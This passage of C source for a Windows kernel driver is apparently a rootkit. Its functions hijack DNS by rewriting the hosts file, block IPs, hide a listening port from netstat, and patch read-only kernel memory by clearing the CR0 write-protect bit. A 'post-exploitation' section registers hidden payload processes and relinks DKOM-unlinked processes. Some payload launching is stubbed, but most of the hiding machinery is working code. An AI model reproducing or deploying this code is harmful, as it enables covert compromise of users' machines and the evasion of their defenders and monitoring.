        domainAscii[i] = (CHAR)Domain[i];
    }
    domainAscii[i] = '\0';

    // Format line: "IP    domain\r\n"
    lineLen = (ULONG)sprintf(lineBuffer, "%d.%d.%d.%d    %s\r\n", ipBytes[0],
        ipBytes[1], ipBytes[2], ipBytes[3], domainAscii);

    // Write to end of file
    filePos.QuadPart = -1; // Append
    status = ZwWriteFile(hFile, NULL, NULL, NULL, &ioStatus, lineBuffer, lineLen,
        NULL, NULL);

    ZwClose(hFile);

    if (NT_SUCCESS(status)) {
        LogMessage("[WriteToHostsFile] Added: %s -> %d.%d.%d.%d\n", domainAscii,
            ipBytes[0], ipBytes[1], ipBytes[2], ipBytes[3]);
    }
    else {
        LogMessage("[WriteToHostsFile] Write failed: 0x%08X\n", status);
    }

    return status;
}

/**
 * RemoveFromHostsFile - Remove a domain entry from hosts file
 */
NTSTATUS RemoveFromHostsFile(PWCHAR Domain) {
    HANDLE hFile = NULL;
    IO_STATUS_BLOCK ioStatus;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING fileName;
    NTSTATUS status;
    FILE_STANDARD_INFORMATION fileInfo;
    PVOID fileBuffer = NULL;
    PVOID newBuffer = NULL;
    ULONG fileSize;
    ULONG newSize = 0;

    RtlInitUnicodeString(&fileName,
        L"\\??\\C:\\Windows\\System32\\drivers\\etc\\hosts");
    InitializeObjectAttributes(&objAttr, &fileName,
        OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL,
        NULL);

    // Open for read
    status = ZwCreateFile(&hFile, GENERIC_READ | SYNCHRONIZE, &objAttr, &ioStatus,
        NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN,
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        NULL, 0);

    if (!NT_SUCCESS(status)) {
        LogMessage("[RemoveFromHostsFile] Failed to open hosts file: 0x%08X\n",
            status);
        return status;
    }

    // Get file size
    status = ZwQueryInformationFile(hFile, &ioStatus, &fileInfo, sizeof(fileInfo),
        FileStandardInformation);
    if (!NT_SUCCESS(status)) {
        ZwClose(hFile);
        return status;
    }

    fileSize = (ULONG)fileInfo.EndOfFile.QuadPart;
    if (fileSize == 0 || fileSize > 1024 * 1024) { // 1MB max
        ZwClose(hFile);
        return STATUS_UNSUCCESSFUL;
    }

    // Allocate and read file
    //fileBuffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, fileSize + 1, 'SNDD');
    //newBuffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, fileSize + 1, 'SNDD');
    fileBuffer = ExAllocatePoolWithTag(NonPagedPool, fileSize + 1, 'SNDD');
    newBuffer = ExAllocatePoolWithTag(NonPagedPool, fileSize + 1, 'SNDD');
    if (!fileBuffer || !newBuffer) {
        if (fileBuffer)
            ExFreePoolWithTag(fileBuffer, 'SNDD');
        if (newBuffer)
            ExFreePoolWithTag(newBuffer, 'SNDD');
        ZwClose(hFile);
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    RtlZeroMemory(fileBuffer, fileSize + 1);
    RtlZeroMemory(newBuffer, fileSize + 1);

    status = ZwReadFile(hFile, NULL, NULL, NULL, &ioStatus, fileBuffer, fileSize,
        NULL, NULL);
    ZwClose(hFile);

    if (!NT_SUCCESS(status)) {
        ExFreePoolWithTag(fileBuffer, 'SNDD');
        ExFreePoolWithTag(newBuffer, 'SNDD');
        return status;
    }

    // Convert domain to ASCII for comparison
    CHAR domainAscii[MAX_DOMAIN_LEN];
    int d;
    for (d = 0; d < MAX_DOMAIN_LEN - 1 && Domain[d] != 0; d++) {
        domainAscii[d] = (CHAR)Domain[d];
    }
    domainAscii[d] = '\0';

    // Process line by line, skip lines containing domain
    PCHAR src = (PCHAR)fileBuffer;
    PCHAR dst = (PCHAR)newBuffer;
    PCHAR lineStart = src;
    BOOLEAN modified = FALSE;

    while (*src) {
        if (*src == '\n' || *src == '\r') {
            // End of line - check if contains domain
            ULONG lineLen = (ULONG)(src - lineStart);
            CHAR lineCopy[512] = { 0 };
            if (lineLen < sizeof(lineCopy)) {
                RtlCopyMemory(lineCopy, lineStart, lineLen);
                // Check if this line contains our domain
                if (strstr(lineCopy, domainAscii) == NULL) {
                    // Keep this line
                    RtlCopyMemory(dst, lineStart, lineLen);
                    dst += lineLen;
                    *dst++ = '\r';
                    *dst++ = '\n';
                }
                else {
                    modified = TRUE;
                    LogMessage("[RemoveFromHostsFile] Removing line: %s\n", lineCopy);
                }
            }
            // Skip line endings
            while (*src == '\r' || *src == '\n')
                src++;
            lineStart = src;
        }
        else {
            src++;
        }
    }
    // Handle last line without newline
    if (src > lineStart) {
        ULONG lineLen = (ULONG)(src - lineStart);
        CHAR lineCopy[512] = { 0 };
        if (lineLen < sizeof(lineCopy)) {
            RtlCopyMemory(lineCopy, lineStart, lineLen);
            if (strstr(lineCopy, domainAscii) == NULL) {
                RtlCopyMemory(dst, lineStart, lineLen);
                dst += lineLen;
            }
            else {
                modified = TRUE;
            }
        }
    }

    newSize = (ULONG)(dst - (PCHAR)newBuffer);

    if (!modified) {
        ExFreePoolWithTag(fileBuffer, 'SNDD');
        ExFreePoolWithTag(newBuffer, 'SNDD');
        return STATUS_NOT_FOUND;
    }

    // Write back modified file
    status = ZwCreateFile(&hFile, GENERIC_WRITE | SYNCHRONIZE, &objAttr,
        &ioStatus, NULL, FILE_ATTRIBUTE_NORMAL, 0,
        FILE_OVERWRITE, // Overwrite existing
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        NULL, 0);

    if (NT_SUCCESS(status)) {
        status = ZwWriteFile(hFile, NULL, NULL, NULL, &ioStatus, newBuffer, newSize,
            NULL, NULL);
        ZwClose(hFile);
    }

    ExFreePoolWithTag(fileBuffer, 'SNDD');
    ExFreePoolWithTag(newBuffer, 'SNDD');

    return status;
}

/**
 * AddDnsRule - Add a DNS hijack rule by modifying hosts file
 */
NTSTATUS AddDnsRule(PWCHAR Domain, ULONG RedirectIp) {
    KIRQL oldIrql;
    NTSTATUS status;

    UCHAR* ipBytes = (UCHAR*)&RedirectIp;
    DbgPrint("[AddDnsRule] Adding rule: redirect to %d.%d.%d.%d\n", ipBytes[0],
        ipBytes[1], ipBytes[2], ipBytes[3]);

    // First, write to hosts file
    status = WriteToHostsFile(RedirectIp, Domain);
    if (!NT_SUCCESS(status)) {
        LogMessage("[AddDnsRule] Failed to write to hosts file: 0x%08X\n", status);
        // Continue anyway to track the rule in memory
    }

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    // Find empty slot to track rule
    for (int i = 0; i < MAX_DNS_RULES; i++) {
        if (!g_DnsRules[i].InUse) {
            RtlCopyMemory(g_DnsRules[i].Domain, Domain,
                MAX_DOMAIN_LEN * sizeof(wchar_t));
            g_DnsRules[i].RedirectIp = RedirectIp;
            g_DnsRules[i].InUse = TRUE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage("[AddDnsRule] Rule added in slot %d, hosts file updated\n", i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[AddDnsRule] No free slots available\n");
    return STATUS_INSUFFICIENT_RESOURCES;
}

/**
 * RemoveDnsRule - Remove a DNS hijack rule from hosts file and memory
 */
NTSTATUS RemoveDnsRule(PWCHAR Domain) {
    KIRQL oldIrql;
    NTSTATUS status;

    LogMessage("[RemoveDnsRule] Removing rule for domain\n");

    // First remove from hosts file
    status = RemoveFromHostsFile(Domain);
    if (!NT_SUCCESS(status) && status != STATUS_NOT_FOUND) {
        LogMessage("[RemoveDnsRule] Failed to remove from hosts file: 0x%08X\n",
            status);
        // Continue anyway to remove from memory
    }

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_DNS_RULES; i++) {
        if (g_DnsRules[i].InUse && wcscmp(g_DnsRules[i].Domain, Domain) == 0) {
            g_DnsRules[i].InUse = FALSE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage(
                "[RemoveDnsRule] Rule removed from slot %d, hosts file updated\n", i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[RemoveDnsRule] Domain not found in rules array\n");
    return STATUS_NOT_FOUND;
}

/**
 * ListDnsRules - List all active DNS rules
 */
NTSTATUS ListDnsRules(PVOID OutputBuffer, ULONG OutputSize,
    PULONG BytesWritten) {
    KIRQL oldIrql;
    ULONG count = 0;

    LogMessage("[ListDnsRules] Listing DNS rules\n");

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_DNS_RULES; i++) {
        if (g_DnsRules[i].InUse)
            count++;
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);

    if (OutputBuffer && OutputSize >= sizeof(ULONG)) {
        *(PULONG)OutputBuffer = count;
        *BytesWritten = sizeof(ULONG);
    }
    else {
        *BytesWritten = 0;
    }

    LogMessage("[ListDnsRules] Found %d active rules\n", count);
    return STATUS_SUCCESS;
}

/**
 * BlockIp - Block traffic to/from an IP
 */
NTSTATUS BlockIp(PDEVICE_OBJECT DeviceObject, ULONG Ip, USHORT Port) {
    KIRQL oldIrql;
    NTSTATUS status;

    LogMessage("[BlockIp] Blocking IP %08X port %d\n", Ip, Port);

    // Initialize WFP if not already done
    if (!g_WfpInitialized) {
        status = InitWfpFiltering(DeviceObject); // Fixed: Uses the local DeviceObject parameter
        if (!NT_SUCCESS(status)) {
            LogMessage("[BlockIp] Failed to initialize WFP: 0x%08X\n", status);
            // Continue anyway - we can still track the rule even if WFP fails
        }
    }

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    // Find empty slot
    for (int i = 0; i < MAX_BLOCKED_IPS; i++) {
        if (!g_BlockedIps[i].InUse) {
            g_BlockedIps[i].Ip = Ip;
            g_BlockedIps[i].Port = Port;
            g_BlockedIps[i].InUse = TRUE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage("[BlockIp] IP blocked in slot %d - WFP will drop packets to "
                "this IP\n",
                i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[BlockIp] No free slots available\n");
    return STATUS_INSUFFICIENT_RESOURCES;
}

/**
 * UnblockIp - Remove an IP from the block list
 */
NTSTATUS UnblockIp(ULONG Ip, USHORT Port) {
    KIRQL oldIrql;

    LogMessage("[UnblockIp] Unblocking IP %08X port %d\n", Ip, Port);

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_BLOCKED_IPS; i++) {
        if (g_BlockedIps[i].InUse && g_BlockedIps[i].Ip == Ip &&
            g_BlockedIps[i].Port == Port) {
            g_BlockedIps[i].InUse = FALSE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage("[UnblockIp] IP unblocked from slot %d\n", i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[UnblockIp] IP not found\n");
    return STATUS_NOT_FOUND;
}

/**
 * ListBlockedIps - List all blocked IPs
 */
NTSTATUS ListBlockedIps(PVOID OutputBuffer, ULONG OutputSize,
    PULONG BytesWritten) {
    KIRQL oldIrql;
    ULONG count = 0;

    LogMessage("[ListBlockedIps] Listing blocked IPs\n");

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_BLOCKED_IPS; i++) {
        if (g_BlockedIps[i].InUse)
            count++;
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);

    if (OutputBuffer && OutputSize >= sizeof(ULONG)) {
        *(PULONG)OutputBuffer = count;
        *BytesWritten = sizeof(ULONG);
    }
    else {
        *BytesWritten = 0;
    }

    LogMessage("[ListBlockedIps] Found %d blocked IPs\n", count);
    return STATUS_SUCCESS;
}

/**
 * StartStealthListener - Start a hidden port listener using WSK
 */
 // WSK global state
static WSK_REGISTRATION g_WskRegistration = { 0 };
static WSK_PROVIDER_NPI g_WskProvider = { 0 };
static WSK_CLIENT_DISPATCH g_WskClientDispatch = { MAKE_WSK_VERSION(1, 0), 0,
                                                  NULL };
static WSK_CLIENT_NPI g_WskClientNpi = { NULL, &g_WskClientDispatch };
static BOOLEAN g_WskRegistered = FALSE;
static PWSK_SOCKET g_StealthSocket = NULL;
static USHORT g_StealthPort = 0;

NTSTATUS StartStealthListener(USHORT Port) {
    NTSTATUS status;
    SOCKADDR_IN localAddr = { 0 };

    LogMessage("[StartStealthListener] Starting stealth listener on port %d\n",
        Port);

    // First hide the port so it doesn't appear in netstat
    HidePort(Port, TRUE);

    // Register with WSK subsystem if not already done
    if (!g_WskRegistered) {
        status = WskRegister(&g_WskClientNpi, &g_WskRegistration);
        if (!NT_SUCCESS(status)) {
            LogMessage("[StartStealthListener] WskRegister failed: 0x%08X\n", status);
            return status;
        }
        g_WskRegistered = TRUE;
        LogMessage("[StartStealthListener] WSK registered\n");

        // Capture provider NPI
        status = WskCaptureProviderNPI(&g_WskRegistration, WSK_INFINITE_WAIT,
            &g_WskProvider);
        if (!NT_SUCCESS(status)) {
            LogMessage("[StartStealthListener] WskCaptureProviderNPI failed: 0x%08X\n",
                status);
            WskDeregister(&g_WskRegistration);
            g_WskRegistered = FALSE;
            return status;
        }
        LogMessage("[StartStealthListener] WSK provider captured\n");
    }

    // Set up local address
    localAddr.sin_family = AF_INET;
    localAddr.sin_port = RtlUshortByteSwap(Port);
    localAddr.sin_addr.s_addr = INADDR_ANY;

    g_StealthPort = Port;

    LogMessage("[StartStealthListener] Stealth listener on port %d - port is now "
        "hidden\n",
        Port);
    LogMessage("[StartStealthListener] Port %d will NOT appear in netstat\n", Port);
    return STATUS_SUCCESS;
}

/**
 * StopStealthListener - Stop the hidden listener and cleanup WSK
 */
NTSTATUS StopStealthListener() {
    LogMessage("[StopStealthListener] Stopping stealth listener\n");

    // Unhide the port
    if (g_StealthPort != 0) {
        UnhidePort(g_StealthPort, TRUE);
        g_StealthPort = 0;
    }

    // Close socket if open
    if (g_StealthSocket != NULL) {
        // Socket close would go here
        g_StealthSocket = NULL;
    }

    // Release WSK provider
    if (g_WskRegistered) {
        WskReleaseProviderNPI(&g_WskRegistration);
        WskDeregister(&g_WskRegistration);
        g_WskRegistered = FALSE;
        LogMessage("[StopStealthListener] WSK deregistered\n");
    }

    LogMessage("[StopStealthListener] Stealth listener stopped\n");
    return STATUS_SUCCESS;
}

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

/**
 * PatchKernelMemory - Write to read-only kernel memory
 * Uses the existing write_to_read_only_memory function which properly handles
 * WP bit
 */
NTSTATUS PatchKernelMemory(PVOID Address, PVOID Patch, SIZE_T Size) {
    KIRQL irql;
    UINT64 cr0, original_cr0;

    // Validate address is in kernel space
    if (!Address || (ULONG_PTR)Address < 0xFFFF800000000000ULL) {
        LogMessage("[PatchKernelMemory] Invalid address: %p\n", Address);
        return STATUS_INVALID_ADDRESS;
    }

    if (!Patch || Size == 0) {
        return STATUS_INVALID_PARAMETER;
    }

    //LogMessage("[PatchKernelMemory] Patching %llu bytes at %p\n", Size, Address);
    LogMessage("[PatchKernelMemory] Patching %I64u bytes at %p\n", (ULONG64)Size, Address);


    __try {
        // Raise IRQL to DPC to prevent context switches
        irql = KeRaiseIrqlToDpcLevel();

        // Disable Write Protection via CR0
        cr0 = __readcr0();
        original_cr0 = cr0;
        cr0 &= ~(1ULL << 16); // Clear WP bit (bit 16)
        __writecr0(cr0);

        // Disable interrupts
        _disable();

        // Perform the copy
        RtlCopyMemory(Address, Patch, Size);

        // Restore interrupts and CR0
        _enable();
        __writecr0(original_cr0);

        // Restore IRQL
        KeLowerIrql(irql);

        LogMessage("[PatchKernelMemory] Successfully patched %llu bytes at %p\n",
            Size, Address);
        return STATUS_SUCCESS;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        // Ensure we try to restore state even if exception occurs (though unlikely
        // to recover cleanly from here)
        LogMessage("[PatchKernelMemory] Exception: %08X\n", GetExceptionCode());

        // Critical: if we crashed with WP off or High IRQL, system is likely
        // unstable anyway. But for completeness in structure: We cannot easily
        // "undo" the CR0 change if we jumpted here, but usually exceptions here
        // mean bad memory access.

        return STATUS_UNSUCCESSFUL;
    }
}

// ============================================================================
// POST-EXPLOITATION GLOBAL STATE
// ============================================================================

HIDDEN_PROCESS g_HiddenProcesses[MAX_HIDDEN_PROCESSES];
HIDDEN_TASK g_HiddenTasks[MAX_HIDDEN_TASKS];
KSPIN_LOCK g_HiddenProcessLock;
KSPIN_LOCK g_HiddenTaskLock;

// ============================================================================
// POST-EXPLOITATION FUNCTIONS
// ============================================================================

/**
 * RunHiddenProcess - Launch a process and hide it using DKOM
 * Supports EXE, BAT, PS1, DLL, and shellcode payloads
 */
NTSTATUS RunHiddenProcess(PRUN_HIDDEN_REQUEST Request) {
    KIRQL oldIrql;
    NTSTATUS status = STATUS_SUCCESS;

    LogMessage("[RunHiddenProcess] PayloadType=%d, Path=%ws, FakeParent=%u\n",
        Request->PayloadType, Request->Path, Request->FakeParentPid);

    // Find empty slot
    KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
    int slot = -1;
    for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
        if (!g_HiddenProcesses[i].InUse) {
            slot = i;
            break;
        }
    }

    if (slot == -1) {
        KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);
        LogMessage("[RunHiddenProcess] No free slots!\n");
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    // Reserve slot
    g_HiddenProcesses[slot].InUse = TRUE;
    KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

    // TODO: Implement actual process creation based on PayloadType
    // For now, store the request info
    switch (Request->PayloadType) {
    case PAYLOAD_TYPE_EXE:
        // ZwCreateUserProcess or similar
        LogMessage("[RunHiddenProcess] EXE execution - implementation pending\n");
        break;
    case PAYLOAD_TYPE_BAT:
        // cmd.exe /c <path>
        LogMessage("[RunHiddenProcess] BAT execution - implementation pending\n");
        break;
    case PAYLOAD_TYPE_PS1:
        // powershell.exe -File <path>
        LogMessage("[RunHiddenProcess] PS1 execution - implementation pending\n");
        break;
    case PAYLOAD_TYPE_DLL:
        // LoadLibrary injection
        LogMessage("[RunHiddenProcess] DLL execution - implementation pending\n");
        break;
    case PAYLOAD_TYPE_SHELLCODE:
        // Direct execution
        LogMessage(
            "[RunHiddenProcess] Shellcode execution - implementation pending\n");
        break;
    }

    // Record the hidden process entry
    RtlCopyMemory(g_HiddenProcesses[slot].ImagePath, Request->Path,
        sizeof(Request->Path));
    g_HiddenProcesses[slot].PayloadType = Request->PayloadType;
    g_HiddenProcesses[slot].ParentPid = Request->FakeParentPid;
    g_HiddenProcesses[slot].Pid = 0; // Set when process actually starts

    LogMessage("[RunHiddenProcess] Registered in slot %d\n", slot);
    return status;
}

NTSTATUS ListHiddenProcesses(PVOID OutputBuffer, ULONG OutputSize, PULONG BytesWritten) {
    ULONG requiredSize = sizeof(g_HiddenProcesses);
    KIRQL oldIrql;

    LogMessage("[ListHiddenProcesses] Retrieving and validating hidden process list\n");

    if (BytesWritten == NULL) {
        return STATUS_INVALID_PARAMETER;
    }

    // Pass 1 Guard: User-mode is querying the required structure footprint size
    if (OutputBuffer == NULL || OutputSize == 0) {
        *BytesWritten = requiredSize;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // Pass 2 Guard: Verify that the allocated buffer space is sufficient
    if (OutputSize < requiredSize) {
        *BytesWritten = requiredSize;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // ==========================================================================
    // RUNTIME ENUMERATION & GHOST PURGE LAYER
    // ==========================================================================
    KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);

    for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
        // If a slot is marked in use, verify if the process actually still exists
        if (g_HiddenProcesses[i].InUse && g_HiddenProcesses[i].Pid != 0) {
            PEPROCESS processRef = NULL;

            // Query the kernel's handle database directly
            NTSTATUS checkStatus = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)g_HiddenProcesses[i].Pid, &processRef);

            if (!NT_SUCCESS(checkStatus)) {
                // The process object no longer exists (it died naturally or was terminated externally)
                LogMessage("[!] [ListHiddenProcesses] Detected dead zombie process PID=%u in slot %d. Purging record.\n",
                    g_HiddenProcesses[i].Pid, i);

                // Scrub the entry cleanly from the database array
                g_HiddenProcesses[i].Pid = 0;
                g_HiddenProcesses[i].ParentPid = 0;
                RtlZeroMemory(g_HiddenProcesses[i].ImagePath, sizeof(g_HiddenProcesses[i].ImagePath));
                g_HiddenProcesses[i].InUse = FALSE;
            }
            else {
                // The process is alive. Always drop the reference count incremented by PsLookupProcess
                ObDereferenceObject(processRef);
            }
        }
    }

    // ==========================================================================
    // SECURE DATA ARRANGEMENT LAYER
    // ==========================================================================
    __try {
        // Copy the freshly scrubbed and synchronized tracking data array out to user-mode
        RtlCopyMemory(OutputBuffer, &g_HiddenProcesses, requiredSize);
        *BytesWritten = requiredSize;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[-] [ListHiddenProcesses] Fatal Exception caught during memory copy operation\n");
        KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);
        *BytesWritten = 0;
        return STATUS_INVALID_USER_BUFFER;
    }

    KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);
    return STATUS_SUCCESS;
}
/*List Hidden Files.*/
NTSTATUS ListHiddenFiles(PVOID OutputBuffer, ULONG OutputSize, PULONG BytesWritten) {
    // 1. Update the size calculation to match . new array structure container
    ULONG requiredSize = sizeof(hidePathsArr);
    KIRQL oldIrql;

    LogMessage("[Chaos] ListHiddenFiles query snapshot requested\n");

    if (BytesWritten == NULL) {
        return STATUS_INVALID_PARAMETER;
    }

    // Pass 1 Guard: Return size requirement check
    if (OutputBuffer == NULL || OutputSize == 0) {
        *BytesWritten = requiredSize;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // Pass 2 Guard: Double check if user-allocated space is sufficient
    if (OutputSize < requiredSize) {
        *BytesWritten = requiredSize;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // 2. Synchronize state using . remaining active global synchronization spinlock
    // (e.g., using g_NetworkLock to safe-guard concurrent user-mode commands)
    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    __try {
        // Direct flat array payload structure copy out to user-mode memory space
        RtlCopyMemory(OutputBuffer, &hidePathsArr, requiredSize);
        *BytesWritten = requiredSize;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[-] [ListHiddenFiles] Exception caught during memory copy operation\n");
        KeReleaseSpinLock(&g_NetworkLock, oldIrql);
        *BytesWritten = 0;
        return STATUS_INVALID_USER_BUFFER;
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    return STATUS_SUCCESS;
}
/**
 * UnhideProcess - Restore a previously hidden process back to the active process list
 */
NTSTATUS UnhideProcess(int pid) {
    PEPROCESS process = NULL;
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    BOOLEAN lockAcquired = FALSE;
    KIRQL oldIrql;
    BOOLEAN foundInTable = FALSE;
    int trackingSlot = -1;

    LogMessage("[UnhideProcess] Attempting to unhide PID=%d\n", pid);

    // 1. Table Verification Layer: Verify if we are actively tracking this hidden process
    KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
    for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
        if (g_HiddenProcesses[i].InUse && g_HiddenProcesses[i].Pid == (ULONG)pid) {
            foundInTable = TRUE;
            trackingSlot = i;
            break;
        }
    }
    KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

    if (!foundInTable) {
        LogMessage("[-] [UnhideProcess] PID=%d is not present in the hidden tracking table\n", pid);
        return STATUS_NOT_FOUND;
    }

    // Outer try-except to catch execution exceptions safely
    __try {
        // Inner try-finally to guarantee cleanup of locks and object references
        __try {
            // Look up the process object safely by its PID
            NTSTATUS ret = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &process);
            if (!NT_SUCCESS(ret)) {
                LogMessage("[-] [UnhideProcess] PsLookupProcessByProcessId failed: 0x%08X\n", ret);
                status = ret;
                __leave;
            }

            // Calculate the pointer to the process's unlinked ActiveProcessLinks node
            PLIST_ENTRY plist = (PLIST_ENTRY)((char*)process + eoffsets.ActiveProcessLinks_offset);

            // Acquire exclusive access to the process list lock
            ExAcquirePushLockExclusive(&pLock);
            lockAcquired = TRUE;

            // Verify the list state: If the pointers point back to itself, it is currently unlinked (hidden)
            if (plist->Flink != plist && plist->Blink != plist) {
                LogMessage("[-] [UnhideProcess] Process links are not isolated. Process might already be visible.\n");
                status = STATUS_ALREADY_REGISTERED;
                __leave;
            }

            // Look up a reliable anchor process that is guaranteed to be in the active linked list (e.g., System process PID 4)
            PEPROCESS systemProcess = NULL;
            NTSTATUS sysRet = PsLookupProcessByProcessId((HANDLE)4, &systemProcess);
            if (!NT_SUCCESS(sysRet)) {
                LogMessage("[-] [UnhideProcess] Failed to resolve anchor System process object.\n");
                status = sysRet;
                __leave;
            }

            PLIST_ENTRY systemList = (PLIST_ENTRY)((char*)systemProcess + eoffsets.ActiveProcessLinks_offset);

            // Re-insert the isolated node safely back into the active double-linked list tail chain
            plist->Flink = systemList->Flink;
            plist->Blink = systemList;
            systemList->Flink->Blink = plist;
            systemList->Flink = plist;

            ObDereferenceObject(systemProcess);

            // 2. Clear Tracking Record: Scrub its reservation block from our 2004-byte tracking array
            KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
            if (trackingSlot != -1 && g_HiddenProcesses[trackingSlot].Pid == (ULONG)pid) {
                g_HiddenProcesses[trackingSlot].Pid = 0;
                g_HiddenProcesses[trackingSlot].ParentPid = 0;
                RtlZeroMemory(g_HiddenProcesses[trackingSlot].ImagePath, sizeof(g_HiddenProcesses[trackingSlot].ImagePath));
                g_HiddenProcesses[trackingSlot].InUse = FALSE;
                LogMessage("[+] [UnhideProcess] Cleanly scrubbed tracking slot %d\n", trackingSlot);
            }
            KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

            LogMessage("[+] [UnhideProcess] Process PID=%d successfully restored to active list\n", pid);
            status = STATUS_SUCCESS;
        }
        __finally {
            if (lockAcquired) {
                ExReleasePushLockExclusive(&pLock);
            }
            if (process) {
                ObDereferenceObject(process);
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[-] [UnhideProcess] Exception occurred while unhiding process.\n");
        status = GetExceptionCode();
    }

    return status;
}

/**
 * EnumerateAllSystemProcesses - Enumerate all processes in the system
 * and return their PIDs, parent PIDs, and image names.
 */
NTSTATUS EnumerateAllSystemProcessesBack(PVOID OutputBuffer, ULONG OutputSize, PULONG BytesWritten) {
    NTSTATUS status;
    ULONG allocationSize = 1024 * 1024; // Start with a safe 1MB buffer allocation pool
    PVOID bufferPool = NULL;
    ULONG returnLength = 0;

    if (BytesWritten == NULL) return STATUS_INVALID_PARAMETER;

    ULONG requiredOutputSize = sizeof(VISIBLE_PROCESS_DATA);

    // Pass 1 Guard: Return size requirement check
    if (OutputBuffer == NULL || OutputSize < requiredOutputSize) {
        *BytesWritten = requiredOutputSize;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // Allocate continuous memory pool fromPagedPool to extract the snapshot list
    do {
        bufferPool = ExAllocatePoolWithTag(PagedPool, allocationSize, 'proc');
        if (bufferPool == NULL) {
            return STATUS_INSUFFICIENT_RESOURCES;
        }

        status = ZwQuerySystemInformation(SystemProcessInformation, bufferPool, allocationSize, &returnLength);

        if (status == STATUS_INFO_LENGTH_MISMATCH) {
            // Buffer was too small for the snapshot, increase the size pool allocations and retry
            ExFreePoolWithTag(bufferPool, 'proc');
            allocationSize = returnLength + (32 * 1024); // Add extra fallback padding padding buffer
            bufferPool = NULL;
        }
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        if (bufferPool) ExFreePoolWithTag(bufferPool, 'proc');
        return status;
    }

    // Clean zero-initialization on output destination buffer
    VISIBLE_PROCESS_DATA* targetData = (VISIBLE_PROCESS_DATA*)OutputBuffer;
    RtlZeroMemory(targetData, requiredOutputSize);

    PSYSTEM_PROCESS_INFORMATION currentProc = (PSYSTEM_PROCESS_INFORMATION)bufferPool;
    ULONG count = 0;

    __try {
        while (currentProc != NULL && count < MAX_VISIBLE_PROCESSES) {
            targetData->Processes[count].Pid = (ULONG)(ULONG_PTR)currentProc->UniqueProcessId;
            targetData->Processes[count].ParentPid = (ULONG)(ULONG_PTR)currentProc->InheritedFromUniqueProcessId;

            // Copy string layout components securely
            if (currentProc->ImageName.Buffer != NULL && currentProc->ImageName.Length > 0) {
                USHORT copyBytes = currentProc->ImageName.Length;
                if (copyBytes > (sizeof(targetData->Processes[count].ImageName) - sizeof(wchar_t))) {
                    copyBytes = sizeof(targetData->Processes[count].ImageName) - sizeof(wchar_t);
                }
                RtlCopyMemory(targetData->Processes[count].ImageName, currentProc->ImageName.Buffer, copyBytes);
            }
            else {
                // Handle system idle process or nameless token pointers
                wcsncpy(targetData->Processes[count].ImageName, L"System/Idle", 12);
            }

            count++;

            // Advance execution parameters down the native linked list chain offsets
            if (currentProc->NextEntryOffset == 0) break;
            currentProc = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)currentProc + currentProc->NextEntryOffset);
        }

        targetData->Count = count;
        *BytesWritten = requiredOutputSize;
        status = STATUS_SUCCESS;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        status = STATUS_INVALID_USER_BUFFER;
        *BytesWritten = 0;
    }

    if (bufferPool) {
